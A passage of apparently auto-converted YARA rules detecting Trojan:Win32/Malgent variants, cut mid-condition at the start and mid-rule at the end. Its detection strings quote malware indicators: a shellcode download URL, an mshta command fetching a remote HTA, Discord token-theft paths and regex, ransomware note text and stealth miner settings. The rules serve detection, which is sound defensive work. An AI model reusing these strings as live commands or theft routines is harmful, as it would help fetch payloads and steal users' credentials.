            ((2 of ($x_10_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 4 of ($x_4_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 4 of ($x_5_*) and 3 of ($x_4_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_4_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_4_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*))) or
            ((2 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_4_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_4_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*))) or
            ((2 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*))) or
            ((3 of ($x_10_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((3 of ($x_10_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 3 of ($x_4_*) and 3 of ($x_3_*))) or
            ((3 of ($x_10_*) and 4 of ($x_4_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 4 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 4 of ($x_4_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 4 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 3 of ($x_4_*))) or
            ((3 of ($x_10_*) and 3 of ($x_5_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 3 of ($x_5_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 3 of ($x_5_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 3 of ($x_5_*) and 2 of ($x_4_*))) or
            ((3 of ($x_10_*) and 4 of ($x_5_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_4_*) and 4 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_4_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_4_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_4_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*))) or
            ((3 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_4_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_4_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*))) or
            ((3 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*))) or
            ((3 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_4_*))) or
            ((3 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_33
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "main.(*hRtzpbdaE).xUiHSldZ8xPiWq" ascii //weight: 3
        $x_3_2 = "main.CGR4sLrYflTYRG" ascii //weight: 3
        $x_2_3 = "main.cv61h3q.func1" ascii //weight: 2
        $x_2_4 = "main.cv61h3q.func2" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_3_*) and 1 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_34
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "main.encryptFile" ascii //weight: 3
        $x_2_2 = "main.writeNote" ascii //weight: 2
        $x_3_3 = "main.makeRansomImage" ascii //weight: 3
        $x_3_4 = "Your files have been stolen and encrypted." ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_35
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "/v3/beacon/cleanup_enc" ascii //weight: 3
        $x_2_2 = "/v3/report_enc" ascii //weight: 2
        $x_2_3 = "CLIP_TEXT:" ascii //weight: 2
        $x_2_4 = "FILE_B64:" ascii //weight: 2
        $x_2_5 = "[keylog] (" ascii //weight: 2
        $x_2_6 = "[+] Token stolen from PID" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_36
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "6"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "http://177.202.71.29:8000/shellc.bin" ascii //weight: 3
        $x_2_2 = "/home/karima/defender_bypass_with_sliver/stager.nim" ascii //weight: 2
        $x_1_3 = "DownloadExecute" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_37
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "dQw4w9WgXcQ:[^\"]*" ascii //weight: 3
        $x_2_2 = "\\discordcanary\\Local Storage\\leveldb\\" ascii //weight: 2
        $x_2_3 = "\\discordptb\\Local Storage\\leveldb\\" ascii //weight: 2
        $x_1_4 = "encrypted_key" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_38
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "XMRIG_STEALTH_MSR" ascii //weight: 2
        $x_3_2 = "XMRIG_STEALTH_DUTY" ascii //weight: 3
        $x_3_3 = "XMRIG_STEALTH_JITTER" ascii //weight: 3
        $x_2_4 = "XMRIG_STEALTH_WINDOW" ascii //weight: 2
        $x_2_5 = "no active pools, stop mining" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_39
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "mshta.exe https://trusteer.ink/rapport/02.hta" ascii //weight: 3
        $x_2_2 = "\\\\?\\globalroot\\systemroot\\system32\\secur32.AcquireCredentialsHandleA" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_40
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "6"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "WinFrameNetworkHost.dll" wide //weight: 2
        $x_2_2 = "krig-miner.exe" ascii //weight: 2
        $x_1_3 = ".?AUDriverError@intel@krig@@" ascii //weight: 1
        $x_1_4 = ".?AUHostError@intel@krig@@" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_41
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "pumpRemoteToVpsNimAsyncContinue" ascii //weight: 3
        $x_3_2 = "startSocksNimAsyncContinue" ascii //weight: 3
        $x_2_3 = "handleFramesNimAsyncContinue" ascii //weight: 2
        $x_2_4 = "@Frame payload too large (>16MB-1)" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_3_*) and 1 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_42
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
